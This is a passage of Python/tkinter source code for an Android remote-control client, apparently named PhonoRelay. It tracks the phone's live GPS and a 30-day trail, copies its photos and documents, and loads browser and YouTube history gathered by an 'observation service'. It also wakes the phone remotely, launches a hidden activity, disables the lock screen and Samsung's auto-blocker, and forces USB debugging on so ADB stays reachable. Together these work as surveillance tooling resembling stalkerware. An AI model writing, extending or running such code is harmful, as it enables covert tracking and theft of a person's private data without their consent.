                                               relancer_exes=False)
            lbl.configure(text=rap2.replace(BSN, chr(10)),
                          fg=COUL["texte"] if ok2 else COUL["rouge"])
        lbl = tk.Label(win, bg=COUL["carte"], fg=COUL["texte"],
                       justify="left", anchor="nw", font=("Consolas", 10))
        lbl.pack_forget()
        Btn = Bouton(win, "↻ Re-scanner (léger, sans relance d'exe)",
                     commande=rebalay, largeur=280, hauteur=28)
        Btn.pack(anchor="w", padx=18, pady=(0, 4))
        def deep():
            lbl.config(text="Scanning approfondi (relance des exes, ~20 s)...")
            ok2, rap2 = self.verifier_versions(silencieux=True,
                                               relancer_exes=True)
            lbl.configure(text=rap2.replace(BSN, chr(10)),
                          fg=COUL["texte"] if ok2 else COUL["rouge"])
        Bouton(win, "🔎 Scan APPROFONDI (relance les exes — quittez pas)",
               commande=deep, largeur=340, hauteur=28).pack(anchor="w",
                                                             padx=18,
                                                             pady=(4, 4))
        tk.Label(win, bg=COUL["carte"], fg=COUL["faible"], font=("Segoe UI", 8),
                 anchor="w",
                 text="La scan inclut le lance/relecture des exes (6 s chacun) : "
                      "c'est la seule preuve IRREFUTABLE de la version embarquée."
                 ).pack(anchor="w", padx=18, pady=(0, 14))

    # ==================================================================
    # ONGLET GPS (dedicated, meme moteur que la fenetre Toplevel)
    # ==================================================================
    def aller_onglet_gps(self):
        self._onglet_choisi = 6          # GPS index (dernier tab)
        self._gele_select = False
        self.onglets.select(self.tab_gps)

    def _remplir_tab_gps(self):
        f = self.tab_gps
        cadre_live = tk.Frame(f, bg=COUL["carte"], highlightbackground=COUL["bord"],
                              highlightthickness=1)
        cadre_live.pack(fill="x", padx=16, pady=(12, 8))
        tk.Label(cadre_live, bg=COUL["carte"], fg=COUL["faible"],
                 font=("Segoe UI", 9, "bold"), text="POSITION EN DIRECT"
                 ).pack(anchor="w", padx=14, pady=(8, 0))
        self.gps_lbl = tk.Label(cadre_live, bg=COUL["carte"], fg=COUL["texte"],
                                anchor="w", justify="left",
                                font=("Consolas", 13, "bold"),
                                text="Recherche des satellites…")
        self.gps_lbl.pack(anchor="w", padx=14, pady=(2, 10))
        cadre_map = tk.Frame(f, bg=COUL["carte"], highlightbackground=COUL["bord"],
                             highlightthickness=1)
        cadre_map.pack(fill="both", expand=True, padx=16, pady=(0, 10))
        barre = tk.Frame(cadre_map, bg=COUL["carte"])
        barre.pack(fill="x", padx=12, pady=(8, 2))
        tk.Label(barre, bg=COUL["carte"], fg=COUL["faible"],
                 font=("Segoe UI", 9, "bold"),
                 text="TRAJET — 30 derniers jours (1 point/minute)").pack(side="left")
        self.gps_lbl_pts = tk.Label(barre, bg=COUL["carte"], fg=COUL["faible"],
                                    font=("Segoe UI", 9))
        self.gps_lbl_pts.pack(side="right")
        self.gps_cv = tk.Canvas(cadre_map, bg="#f6f9fc", highlightthickness=0,
                                bd=0)
        self.gps_cv.pack(fill="both", expand=True, padx=12, pady=(0, 10))
        self.gps_cv.create_text(400, 170, text="Activez le GPS via la tuile "
                                "🗺 du Tableau de bord ou touchez un flux.",
                                fill=COUL["faible"], font=("Segoe UI", 10))
        self._gps_cycle_onglet()

    def _gps_cycle_onglet(self):
        """Live pour L'ONGLET (léger : seulement si l'onglet est affiché)."""
        try:
            try_idx = self.onglets.tab(self.onglets.select(), 'text')
            if ('GPS' in try_idx) and self.connecte:
                def travail():
                    try:
                        pos = json.loads(http_get_text(
                            f"http://{self.ip.get().strip()}:8888/gps?t={self.token.get().strip()}",
                            timeout=6))[0]
                        trail = None
                        if (not hasattr(self, "_gt_ts")
                                or time.time() - self._gt_ts > 55):
                            trail = json.loads(http_get_text(
                                f"http://{self.ip.get().strip()}:8888/trail?t={self.token.get().strip()}",
                                timeout=25))
                            self._gt_ts = time.time()
                            self._gt_cache = trail
                        def maj():
                            if "erreur" in pos:
                                self.gps_lbl.config(
                                    text=f"Position indisponible — {pos['erreur']}",
                                    fg=COUL["rouge"])
                            else:
                                self.gps_lbl.config(
                                    text=f"📍 lat {pos.get('lat',0):+.6f}  lon "
                                         f"{pos.get('lon',0):+.6f}  "
                                         f"{pos.get('vit',0)} km/h  ±{pos.get('prec','?')} m",
                                    fg=COUL["texte"])
                            self._dessiner_trajet()
                        self.sur_ui(maj)
                    except Exception:
                        pass
                threading.Thread(target=travail, daemon=True).start()
        except Exception:
            pass
        self.after(10_000, self._gps_cycle_onglet)

    # ==================================================================
    # MOLETTE UNIVERSELLE (v3.26) — chaque onglet roule son propre contenu
    # ==================================================================
    def _trouve_canvas(self, w, prof=0):
        """Premier Canvas CONTENTANT (non widget-bouton) du tab donné."""
        if prof > 7:
            return None
        for c in w.winfo_children():
            if isinstance(c, tk.Canvas) and not isinstance(c, Bouton):
                return c
            r = self._trouve_canvas(c, prof + 1)
            if r:
                return r
        return None

    def reveiller_tel_a_la_demandede(self):
        """🔔 RÉVEIL MANUEL : l'utilisateur appuie, le tel s'éveille.
        Enchaîne TOUTES les techniques connues, tolérant à chaque échec :
        1. ADB keyevent WAKEUP (écran électrique)
        2. radio /cmd?action=wake (WakeLock app-side)
        3. am start de l'activité cachée (bootstrap service)
        4. si canal ADB mort : offre Multi-can après rapport."""
        ip = self.ip.get().strip() or ("192.168.1.98" if os.path.isfile(
            os.path.join(BASE, "derniere_relay.txt")) else "")
        if not ip:
            messagebox.showwarning("PhonoRelay", "Aucune IP connue — détectez/"
                                   "connectez d'abord (ou branchez un câble).")
            return
        def travail():
            resultats = []
            self.note("[🔔] RÉVEIL MANUEL du téléphone en cours...", "info")
            kits = self._reveil_totaux(ip)
            self.note("    voies réussies : " +
                      (", ".join(kits) if kits else "aucune"), "info")
            # essayer de connecter les canaux ADB d'abord (rapide)
            if adb:
                subprocess.run([adb, "connect", f"{ip}:5555"], capture_output=True,
                               timeout=15, creationflags=subprocess.CREATE_NO_WINDOW)
            # 1. keyevent WAKEUP
            if adb:
                r1 = subprocess.run([adb, "-s", f"{ip}:5555", "shell", "input",
                                     "keyevent", "KEYCODE_WAKEUP"],
                                    capture_output=True, timeout=15,
                                    creationflags=subprocess.CREATE_NO_WINDOW)
                resultats.append(("keyevent WAKEUP", r1.returncode == 0))
            # 2. /cmd?action=wake (radio — marche même sans ADB)
            try:
                rep = http_get_text(
                    f"http://{ip}:8888/cmd?action=wake&t={self.token.get().strip()}",
                    timeout=6)
                ok_radio = '"ok":true' in rep.lower().replace(" ", "")
                resultats.append(("radio /cmd wake", ok_radio))
            except Exception as e:
                resultats.append(("radio /cmd wake", False))
            # 3. am start (relance la couche application)
            if adb:
                r3 = subprocess.run([adb, "-s", f"{ip}:5555", "shell", "am",
                                     "start", "-n",
                                     "fr.perso.phonerelay/.MainActivity"],
                                    capture_output=True, timeout=20,
                                    creationflags=subprocess.CREATE_NO_WINDOW)
                resultats.append(("am start (bootstrap)",
                                  "Error" not in (r3.stdout or "")))
            # rapport : noms + statut
            self.note("[🔔] Rapport de réveil :", "info")
            for nom, ok in resultats:
                self.note(f"    {'✓' if ok else '✗'} {nom}",
                          "ok" if ok else "ko")
            # feed retour utilisateur : au moins 1 voie ?
            if any(ok for _, ok in resultats):
                self.note("[OK] Téléphone réveillé — le service embarque "
                          "l'ordre ; l'écran du tel s'est allumé si permis.",
                          "ok")
            else:
                self.note("[X] Aucun canal n'a répondu : lancez 📶 Multi-can "
                          "ou branchez le câble 30 s — puis re-cliquez 🔔.",
                          "ko")
        threading.Thread(target=travail, daemon=True).start()

    def _molette_globale(self):
        def roule(e):
            try:
                tab = self.onglets.nametowidget(self.onglets.select())
            except Exception:
                return
            cv = self._trouve_canvas(tab)
            if cv:
                pas = -1 * (int(e.delta) // 120)
                try: cv.yview_scroll(pas, "units")
                except Exception: pass
        self.bind_all("<MouseWheel>", roule, add="+")


    def _wrapper_scroll(self, tab_attr):
        """Transformer tab en wrapper scrollable (canvas + scrollbar + pano)."""
        tab = getattr(self, tab_attr)
        for w in tab.winfo_children():
            w.destroy()
        cont = tk.Frame(tab, bg=COUL["fond"])
        cont.pack(fill="both", expand=True)
        cv = tk.Canvas(cont, bg=COUL["fond"], highlightthickness=0, bd=0)
        sb = ttk.Scrollbar(cont, orient="vertical", command=cv.yview)
        pano = tk.Frame(cv, bg=COUL["fond"])
        pano.bind("<Configure>", lambda e: cv.configure(scrollregion=cv.bbox("all")))
        cv.create_window((0,0), window=pano, anchor="nw", tags="wrp")
        def adapt(e): cv.itemconfigure("wrp", width=e.width)
        cv.bind("<Configure>", adapt)
        cv.configure(yscrollcommand=sb.set)
        cv.pack(side="left", fill="both", expand=True)
        sb.pack(side="right", fill="y")
        return pano

    # ==================================================================
    # ONGLET REGLAGES — grille 3 colonnes, tout sur un seul ecran
    # ==================================================================
    def _remplir_tab_collecte(self):
        haut = tk.Frame(self.tab_collecte, bg=COUL["fond"])
        haut.pack(fill="x", padx=12, pady=(10, 4))
        tk.Label(haut, bg=COUL["fond"], fg=COUL["faible"], font=("Segoe UI", 9),
                 text="Rapatriement des photos, vidéos et documents du téléphone"
                 ).pack(side="left")
        Bouton(haut, "Synchroniser", commande=self.collecte_maintenant,
               largeur=140, hauteur=28).pack(side="right", padx=4)
        Bouton(haut, "Rapport d'activité", commande=self.collecte_rapport,
               largeur=160, hauteur=28).pack(side="right", padx=4)
        Bouton(haut, "Ouvrir le dossier", commande=self.collecte_ouvrir_dossier,
               largeur=140, hauteur=28).pack(side="right", padx=4)

        self.lbl_collecte = tk.Label(self.tab_collecte, bg=COUL["fond"],
                                     fg=COUL["faible"], anchor="w",
                                     font=("Segoe UI", 8), text="")
        self.lbl_collecte.pack(fill="x", padx=14)

        bas = tk.Frame(self.tab_collecte, bg=COUL["fond"])
        bas.pack(fill="both", expand=True)

        histo = tk.Frame(bas, bg=COUL["carte"],
                         highlightbackground=COUL["bord"], highlightthickness=1)
        histo.pack(side="right", fill="both", expand=True, padx=(0, 12), pady=8)
        barre_h = tk.Frame(histo, bg=COUL["carte"])
        barre_h.pack(fill="x", padx=8, pady=(8, 4))
        tk.Label(barre_h, bg=COUL["carte"], fg=COUL["accent2"],
                 font=("Segoe UI", 9, "bold"), text="🌐 HISTORIQUE").pack(side="left")
        self.var_source = tk.StringVar(value="chrome")
        ttk.Combobox(barre_h, textvariable=self.var_source,
                     values=("chrome", "youtube"), state="readonly",
                     width=10).pack(side="left", padx=6)
        self.var_jours_histo = tk.Spinbox(barre_h, from_=1, to=30, width=4)
        self.var_jours_histo.delete(0, "end")
        self.var_jours_histo.insert(0, "7")
        self.var_jours_histo.pack(side="left")
        tk.Label(barre_h, bg=COUL["carte"], fg=COUL["faible"],
                 font=("Segoe UI", 8), text="jours").pack(side="left", padx=(4, 8))
        Bouton(barre_h, "Charger", commande=self.historique_charger,
               largeur=100, hauteur=26).pack(side="left")

        self.tv_histo = ttk.Treeview(histo, columns=("titre", "date", "url"),
                                     show="headings", height=14)
        for col, titre, larg in (("titre", "Page", 300),
                                 ("date", "Vu le", 130),
                                 ("url", "Adresse", 260)):
            self.tv_histo.heading(col, text=titre)
            self.tv_histo.column(col, width=larg, anchor="w")
        asc_h = ttk.Scrollbar(histo, orient="vertical",
                              command=self.tv_histo.yview)
        self.tv_histo.configure(yscrollcommand=asc_h.set)
        self.tv_histo.pack(side="left", fill="both", expand=True, padx=(8, 0),
                           pady=(0, 8))
        asc_h.pack(side="right", fill="y", pady=(0, 8))
        self.tv_histo.bind("<Double-1>", self.historique_ouvrir)
        self.lbl_histo = tk.Label(histo, bg=COUL["carte"], fg=COUL["faible"],
                                  anchor="w", font=("Segoe UI", 8), text="")
        self.lbl_histo.pack(fill="x", padx=8, pady=(0, 6))

        cadre = tk.Frame(bas, bg=COUL["carte"],
                         highlightbackground=COUL["bord"], highlightthickness=1)
        cadre.pack(side="left", fill="both", expand=True, padx=12, pady=8)
        self.tv_collecte = ttk.Treeview(cadre, columns=("fichier", "taille", "date"),
                                        show="headings", height=18)
        for col, titre, larg in (("fichier", "Fichier", 420),
                                 ("taille", "Taille", 90),
                                 ("date", "Modifié", 150)):
            self.tv_collecte.heading(col, text=titre)
            self.tv_collecte.column(col, width=larg, anchor="w")
        asc = ttk.Scrollbar(cadre, orient="vertical",
                            command=self.tv_collecte.yview)
        self.tv_collecte.configure(yscrollcommand=asc.set)
        self.tv_collecte.pack(side="left", fill="both", expand=True)
        asc.pack(side="right", fill="y")
        self.tv_collecte.bind("<Double-1>", self.collecte_ouvrir_fichier)

        tk.Label(self.tab_collecte, bg=COUL["fond"], fg=COUL["faible"],
                 font=("Segoe UI", 7), anchor="w", justify="left",
                 text="Historique relevé par l'application (service d'observation) "
                      "dans Chrome, Samsung Internet, Firefox et YouTube. Les mots "
                      "de passe restent hors de portée sans root. Si la liste est "
                      "vide : vérifier que le service d'observation est activé."
                 ).pack(fill="x", padx=14, pady=(0, 8))
        self.collecte_lister()

    def _remplir_tab_regl(self):
        f = self._wrapper_scroll('tab_regl')
        pano = tk.Frame(f, bg=COUL["fond"])
        pano.pack(fill="both", expand=True, padx=10, pady=8)
        for c in range(3):
            pano.grid_columnconfigure(c, weight=1, uniform="regl")
        pano.grid_rowconfigure(0, weight=1)

        # ---------- carte = colonne ; sections empilees compactes ----------
        def carte(colonne, titre_sections):
            card = tk.Frame(pano, bg=COUL["carte"], highlightbackground=COUL["bord"],
                            highlightthickness=1)
            card.grid(row=0, column=colonne, sticky="nsew", padx=5, pady=4)
            inner = tk.Frame(card, bg=COUL["carte"])
            inner.pack(fill="both", expand=True, padx=10, pady=8)
            n = {"i": 0}
            def section(titre):
                tk.Label(inner, bg=COUL["carte"], fg=COUL["accent2"], anchor="w",
                         font=("Segoe UI", 9, "bold"),
                         text=titre).grid(row=n["i"], column=0, columnspan=3,
                                          sticky="ew", pady=(8, 1))
                n["i"] += 1
            def reg(libelle, cle, choix=None, mini=0, maxi=100, verrou=None,
                    texte=False):
                r = n["i"]
                tk.Label(inner, bg=COUL["carte"], fg=COUL["texte"], anchor="w",
                         font=("Segoe UI", 8), text=libelle).grid(
                    row=r, column=0, sticky="w", pady=1)
                jj = {"row": r, "column": 1, "sticky": "ew", "padx": (6, 0)}
                if texte:
                    var_t = tk.StringVar(value=str(REGL[cle]))
                    e2 = ttk.Entry(inner, textvariable=var_t, width=12,
                                   font=("Segoe UI", 9))
                    e2.grid(**jj)
                    def maj_t(_e=None):
                        REGL[cle] = var_t.get(); REGL.sauver()
                    e2.bind("<FocusOut>", maj_t); e2.bind("<Return>", maj_t)
                elif choix:
                    var_c = tk.StringVar(value=str(REGL[cle]))
                    cb2 = ttk.Combobox(inner, textvariable=var_c, values=choix,
                                       state="readonly", width=7,
                                       font=("Segoe UI", 9))
                    cb2.grid(**jj)
                    def maj_cb(_e=None):
                        REGL[cle] = var_c.get(); REGL.sauver()
                        if verrou: self._verrou_manual(verrou)
                    cb2.bind("<<ComboboxSelected>>", maj_cb)
                else:
                    var_i = tk.IntVar(value=int(REGL[cle]))
                    sl = ttk.Scale(inner, from_=mini, to=maxi, variable=var_i,
                                   orient="horizontal")
                    sl.grid(**jj)
                    lv = tk.Label(inner, bg=COUL["carte"], fg=COUL["accent2"],
                                  width=5, font=("Segoe UI", 8, "bold"))
                    lv.grid(row=r, column=2, sticky="w")
                    def maj_sl(_e=None):
                        v = int(var_i.get())
                        REGL[cle] = v; REGL.sauver(); lv.config(text=str(v))
                        if verrou: self._verrou_manual(verrou)
                    sl.configure(command=maj_sl)
                    lv.config(text=str(var_i.get()))
                n["i"] += 1
            def interrupt(cle, libelle):
                r = n["i"]
                var_b = tk.BooleanVar(value=bool(REGL[cle]))
                cb3 = tk.Checkbutton(inner, text=libelle, variable=var_b,
                                     bg=COUL["carte"], fg=COUL["texte"],
                                     font=("Segoe UI", 8), anchor="w")
                cb3.grid(row=r, column=0, columnspan=3, sticky="w")
                def maj_ck():
                    REGL[cle] = bool(var_b.get()); REGL.sauver()
                cb3.configure(command=maj_ck)
                n["i"] += 1
            return section, reg, interrupt, inner, n

        # ================ COLONNE 1 : VIDEO ================
        sect1, reg1, int1, inner1, n1 = carte(0, None)
        sect1("🎥 VIDÉO")
        reg1("Largeur", "video_largeur", mini=320, maxi=1920,
             verrou="video_largeur")
        reg1("Qualité JPEG", "video_qualite", mini=20, maxi=90,
             verrou="video_qualite")
        reg1("Interval images (ms)", "video_interval_ms", mini=0, maxi=1000,
             verrou="video_interval_ms")
        reg1("Limite FPS", "video_fps_client", mini=0, maxi=60)
        reg1("Rotation (°)", "video_rotation", mini=0, maxi=270)
        int1("video_miroir", "Effet miroir")
        sect1("🖥 ÉCRAN")
        reg1("Largeur", "ecran_largeur", mini=360, maxi=1440,
             verrou="ecran_largeur")
        reg1("Qualité", "ecran_qualite", mini=25, maxi=90)
        reg1("Densité (dpi)", "ecran_densite", mini=80, maxi=320)

        # ================ COLONNE 2 : AUDIO + PHOTO ================
        sect2, reg2, int2, inner2, n2 = carte(1, None)
        sect2("🎙 AUDIO")
        reg2("Fréquence", "audio_frequence",
             choix=["16000", "22050", "32000", "44100", "48000"])
        reg2("Gain (%)", "audio_gain", mini=50, maxi=300)
        reg2("Volume", "volume", mini=0, maxi=100)
        int2("audio_sourdine", "Sourdine PC")
        sect2("📸 PHOTO")
        reg2("Format", "photo_format", choix=["jpg", "png"])
        reg2("Qualité", "photo_qualite", mini=50, maxi=100)
        reg2("Dossier", "photos_dossier", texte=True)

        # ================ COLONNE 3 : RESEAU + INTERFACE ================
        sect3, reg3, int3, inner3, n3 = carte(2, None)
        sect3("🌐 RÉSEAU")
        reg3("Découverte (s)", "detection_secondes", mini=3, maxi=20)
        reg3("Balise tel (s)", "balise_interval_s", mini=2, maxi=15)
        reg3("Surveillant (s)", "surveillant_intervalle_s", mini=15, maxi=180)
        reg3("Auto-réveil (s)", "auto_reveil_delai_s", mini=30, maxi=300)
        sect3("🪟 INTERFACE")
        reg3("Fenêtre largeur", "fenetre_taille", mini=400, maxi=1400)
        int3("fenetre_toujours_visible", "Toujours au 1er plan")
        reg3("Console (px)", "console_hauteur", mini=80, maxi=620)
        reg3("Journal (lignes)", "journal_lignes_max", mini=100, maxi=3000)

        # ---- VERROUILLAGE AUTOMATIQUE (demande utilisateur du 15/12) ----
        sect3("🔒 VERROUILLAGE AUTOMATIQUE")
        r_v = n3["i"]
        self.lbl_verrou = tk.Label(inner3, bg=COUL["carte"], fg=COUL["faible"],
                                   anchor="w", justify="left", wraplength=230,
                                   font=("Segoe UI", 8), text="état inconnu")
        self.lbl_verrou.grid(row=r_v, column=0, columnspan=3, sticky="ew", pady=1)
        n3["i"] += 1
        r_c = n3["i"]
        tk.Label(inner3, bg=COUL["carte"], fg=COUL["texte"], anchor="w",
                 font=("Segoe UI", 8), text="Code écran").grid(
            row=r_c, column=0, sticky="w", pady=1)
        self.var_code_ecran = tk.StringVar()
        ttk.Entry(inner3, textvariable=self.var_code_ecran, width=12,
                  show="•", font=("Segoe UI", 9)).grid(
            row=r_c, column=1, columnspan=2, sticky="ew", padx=(6, 0))
        n3["i"] += 1
        r_b = n3["i"]
        barre_v = tk.Frame(inner3, bg=COUL["carte"])
        barre_v.grid(row=r_b, column=0, columnspan=3, sticky="ew", pady=(3, 0))
        Bouton(barre_v, "Désactiver", commande=self.verrou_desactiver,
               largeur=110, hauteur=26).pack(side="left")
        Bouton(barre_v, "Réactiver", commande=self.verrou_reactiver,
               largeur=100, hauteur=26).pack(side="left", padx=4)
        Bouton(barre_v, "État", commande=self.verrou_etat,
               largeur=70, hauteur=26).pack(side="left")
        n3["i"] += 1
        r_e = n3["i"]
        tk.Label(inner3, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 justify="left", wraplength=230, font=("Segoe UI", 7),
                 text="Écran maintenu allumé, verrouillage coupé, réappliqué "
                      "chaque minute. Sans code, ADB reste joignable après reboot."
                 ).grid(row=r_e, column=0, columnspan=3, sticky="ew", pady=(3, 0))
        n3["i"] += 1

        # ---- DÉBOGAGE USB + BLOCAGE AUTO (Samsung) ----
        sect3("🔌 DÉBOGAGE USB & BLOCAGE AUTO")
        r_u = n3["i"]
        self.lbl_usbdebug = tk.Label(inner3, bg=COUL["carte"], fg=COUL["faible"],
                                     anchor="w", justify="left", wraplength=230,
                                     font=("Segoe UI", 8), text="état inconnu")
        self.lbl_usbdebug.grid(row=r_u, column=0, columnspan=3, sticky="ew", pady=1)
        n3["i"] += 1
        r_ub = n3["i"]
        barre_u = tk.Frame(inner3, bg=COUL["carte"])
        barre_u.grid(row=r_ub, column=0, columnspan=3, sticky="ew", pady=(3, 0))
        Bouton(barre_u, "Appliquer", commande=self.usb_debug_appliquer,
               largeur=110, hauteur=26).pack(side="left")
        Bouton(barre_u, "État", commande=self.usb_debug_etat_ui,
               largeur=70, hauteur=26).pack(side="left", padx=4)
        n3["i"] += 1
        r_uc = n3["i"]
        var_ud = tk.BooleanVar(value=bool(REGL.get("usb_debug_auto", True)))
        cb_ud = tk.Checkbutton(inner3, text="Automatique (Blocage auto OFF + Débogage USB ON)",
                               variable=var_ud, bg=COUL["carte"], fg=COUL["texte"],
                               font=("Segoe UI", 8), anchor="w")
        cb_ud.grid(row=r_uc, column=0, columnspan=3, sticky="w")
        def maj_ud():
            REGL["usb_debug_auto"] = bool(var_ud.get()); REGL.sauver()
        cb_ud.configure(command=maj_ud)
        n3["i"] += 1

        # bas : auto-débit + reset
        # zone ASSISTANT (interne) : cadre repliable en bas de l'onglet
        host = tk.Frame(f, bg=COUL["carte"], highlightbackground=COUL["bord"],
                        highlightthickness=1)
        head = tk.Frame(host, bg=COUL["carte"])
        head.pack(fill="x")
        lab_h = tk.Label(head, bg=COUL["carte"], fg=COUL["faible"],
                         font=("Segoe UI", 9, "bold"),
                         text="➕ Assistant nouveau téléphone — clic sur le "
                              "bouton de la barre du haut pour ouvrir ici")
        lab_h.pack(side="left", padx=10, pady=4)
        self._onboarding_zone = host
        self._onboarding_head = lab_h

        bas = tk.Frame(f, bg=COUL["fond"])
        bas.pack(fill="x", padx=12, pady=(0, 6))
        vac = tk.BooleanVar(value=bool(REGL.get("auto_debit", True)))
        cb_auto = tk.Checkbutton(bas,
            text="⚖ Adapter automatiquement au débit du réseau",
            variable=vac, bg=COUL["fond"], fg=COUL["accent2"],
            font=("Segoe UI", 9, "bold"), anchor="w")
        cb_auto.pack(side="left")
        def maj_ad():
            REGL["auto_debit"] = bool(vac.get()); REGL.sauver()
            self.note("[⚖] Régulateur auto-débit : "
                      + ("ACTIVÉ" if vac.get() else "DÉSACTIVÉ"), "ok")
        cb_auto.configure(command=maj_ad)
        Bouton(bas, "↺ Défauts", commande=self.regl_par_defaut,
               largeur=110, hauteur=26).pack(side="right", padx=8)
        tk.Label(bas, bg=COUL["fond"], fg=COUL["faible"], font=("Segoe UI", 7),
                 text="Appliqué au prochain flux. Curseur touché = verrouillé "
                      "contre l'auto-réglage.").pack(side="right", padx=4)

    # ================= COLLECTE AUTOMATIQUE =================
    def _dossier_collecte(self):
        nom = str(REGL.get("collecte_dossier") or "Collecte")
        chemin = os.path.join(BASE, nom)
        os.makedirs(chemin, exist_ok=True)
        return chemin

    def _collecte_serial(self):
        adb = adb_exe()
        if not adb:
            return None
        return self._serial_pour_adb(adb, self.ip.get().strip())

    def collecte_maintenant(self, silencieux=False):
        def travail():
            # la recherche du transport ADB (adb connect, timeout 20 s) se fait
            # dans le thread : l'interface reste réactive même sans appareil.
            ser = self._collecte_serial()
            if not ser:
                self.sur_ui(lambda: self.lbl_collecte.config(
                    text="appareil injoignable (ni USB ni Wi-Fi)"))
                if not silencieux:
                    self.note("[X] Aucun appareil joignable (ni USB ni Wi-Fi).", "ko")
                return
            if REGL.get("usb_mtp_auto"):
                collecte.forcer_mtp(ser)
            dest = self._dossier_collecte()
            copies, ignores, octets = collecte.synchroniser_photos(
                ser, dest, journal=lambda m: self.note(f"[+] {m}", "ok"),
                ip=self.ip.get().strip(), token=self.token.get().strip())
            self.sur_ui(lambda: self.lbl_collecte.config(
                text=f"{copies} fichier(s) récupéré(s), {octets // 1024} ko — "
                     f"{ignores} déjà présents"))
            if copies:
                self.note(f"[OK] {copies} fichier(s) rapatrié(s) dans {dest}", "ok")
                self.sur_ui(self.collecte_lister)
            elif not silencieux:
                self.note("[i] Rien de nouveau.", "info")
        threading.Thread(target=travail, daemon=True).start()

    def historique_charger(self):
        ip = self.ip.get().strip()
        token = self.token.get().strip()
        if not ip or not token:
            self.note("[X] Balise non reçue : appareil introuvable.", "ko")
            return
        source = self.var_source.get()
        try:
            jours = int(self.var_jours_histo.get())
        except Exception:
            jours = 7
        self.lbl_histo.config(text="chargement…")

        def travail():
            rep = collecte.historique(ip, token, source, jours)
            for ligne in self.tv_histo.get_children():
                self.sur_ui(lambda l=ligne: self.tv_histo.delete(l))
            if not isinstance(rep, dict) or rep.get("disponible") is False:
                raison = (rep or {}).get("raison") or (rep or {}).get("_erreur") or "?"
                self.sur_ui(lambda: self.lbl_histo.config(
                    text=f"indisponible : {raison}"))
                return
            lignes = rep.get("lignes") or []
            for item in lignes[:500]:
                titre = (item.get("titre") or "(sans titre)")[:90]
                date = datetime.fromtimestamp((item.get("date") or 0) / 1000) \
                    .strftime("%d/%m/%Y %H:%M") if item.get("date") else ""
                url = item.get("url") or ""

                def ajouter(t=titre, d=date, u=url):
                    self.tv_histo.insert("", "end", values=(t, d, u),
                                         tags=(u,))
                self.sur_ui(ajouter)
            self.sur_ui(lambda: self.lbl_histo.config(
                text=f"{len(lignes)} entrée(s) — double-clic pour ouvrir"))

        threading.Thread(target=travail, daemon=True).start()

    def historique_ouvrir(self, _evt=None):
        choix = self.tv_histo.selection()
        if not choix:
            return
        url = self.tv_histo.item(choix[0], "values")[2]
        if url:
            import webbrowser
            webbrowser.open(url)

    def collecte_rapport(self):
        def travail():
            ser = self._collecte_serial()
            if not ser:
                self.note("[X] Aucun appareil joignable.", "ko")
                return
            chemin = collecte.rapport(ser, self._dossier_collecte())
            self.note(f"[OK] Rapport écrit : {chemin}", "ok")
            self.sur_ui(self.collecte_lister)
        threading.Thread(target=travail, daemon=True).start()

    def collecte_lister(self):
        if not hasattr(self, "tv_collecte"):
            return
        for ligne in self.tv_collecte.get_children():
            self.tv_collecte.delete(ligne)
        racine = self._dossier_collecte()
        for dossier, _sous, fichiers in os.walk(racine):
            for nom in fichiers:
                if nom.startswith("_"):
                    continue
                chemin = os.path.join(dossier, nom)
                try:
                    stat = os.stat(chemin)
                except Exception:
                    continue
                taille = f"{stat.st_size // 1024} ko" if stat.st_size < 1048576 \
                    else f"{stat.st_size / 1048576:.1f} Mo"
                date = datetime.fromtimestamp(stat.st_mtime).strftime("%d/%m/%Y %H:%M")
                self.tv_collecte.insert("", "end", iid=chemin,
                                        values=(nom, taille, date))

    def collecte_ouvrir_dossier(self):
        try:
            os.startfile(self._dossier_collecte())
        except Exception as e:
            self.note(f"[X] Ouverture impossible : {e}", "ko")

    def collecte_ouvrir_fichier(self, _evt=None):
        choix = self.tv_collecte.selection()
        if choix:
            try:
                os.startfile(choix[0])
            except Exception as e:
                self.note(f"[X] {e}", "ko")

    def _boucle_collecte(self):
        try:
            if REGL.get("collecte_auto") and self.ip.get().strip():
                self.collecte_maintenant(silencieux=True)
        except Exception:
            pass
        try:
            delai = max(2, int(REGL.get("collecte_intervalle_min", 15))) * 60_000
            self.after(delai, self._boucle_collecte)
        except Exception:
            pass

    # ================= VERROUILLAGE AUTOMATIQUE =================
    def _verrou_cmd(self, args, timeout=12, ip=None):
        """Exécute une commande shell sur le téléphone. Su d'abord, shell sinon.

        Sans root, locksettings/settings/svc passent très bien en shell : le su
        n'est qu'une ceinture pour les ROM tatillonnes. `ip` est fourni par
        l'appelant : StringVar.get() n'est pas sûr depuis un thread.
        """
        adb = adb_exe()
        ip = ip if ip is not None else self.ip.get().strip()
        if not adb:
            return (1, "adb introuvable")
        serial = self._serial_pour_adb(adb, ip)
        if not serial:
            return (1, "aucun appareil joignable (ni USB ni Wi-Fi)")
        try:
            r = subprocess.run([adb, "-s", serial, "shell", *args],
                               capture_output=True, text=True, timeout=timeout,
                               creationflags=subprocess.CREATE_NO_WINDOW)
            if r.returncode != 0 and self._su_dispo(adb, serial):
                r = subprocess.run([adb, "-s", serial, "shell", "su", "-c",
                                    " ".join(args)],
                                   capture_output=True, text=True, timeout=timeout,
                                   creationflags=subprocess.CREATE_NO_WINDOW)
            return (r.returncode, ((r.stdout or "") + (r.stderr or "")).strip())
        except Exception as e:
            return (1, str(e))

    def _appareils(self, adb):
        """Séries réellement en état « device » (jamais « offline »)."""
        try:
            r = subprocess.run([adb, "devices"], capture_output=True, text=True,
                               timeout=12, creationflags=subprocess.CREATE_NO_WINDOW)
        except Exception:
            return []
        lignes = (r.stdout or "").splitlines()[1:]
        return [l.split("\t")[0].strip() for l in lignes if "\tdevice" in l]

    def _serial_pour_adb(self, adb, ip):
        """Préfère le Wi-Fi de l'appareil suivi, sinon le premier appareil sain.

        Le Wi-Fi d'ADB tombe quand l'écran dort : le câble doit reprendre la main
        sans que l'utilisateur ait à toucher quoi que ce soit.
        """
        if ip:
            serial = f"{ip}:5555"
            try:
                subprocess.run([adb, "connect", serial], capture_output=True,
                               timeout=20,
                               creationflags=subprocess.CREATE_NO_WINDOW)
            except Exception:
                pass
            if serial in self._appareils(adb):
                return serial
        devices = self._appareils(adb)
        return devices[0] if devices else None

    def _su_dispo(self, adb, serial):
        """su n'existe pas partout (Galaxy non rooté) : on le teste une fois."""
        cache = getattr(self, "_su_cache", None)
        if cache is None:
            try:
                r = subprocess.run([adb, "-s", serial, "shell", "which", "su"],
                                   capture_output=True, text=True, timeout=10,
                                   creationflags=subprocess.CREATE_NO_WINDOW)
                cache = "su" in (r.stdout or "")
            except Exception:
                cache = False
            self._su_cache = cache
        return cache

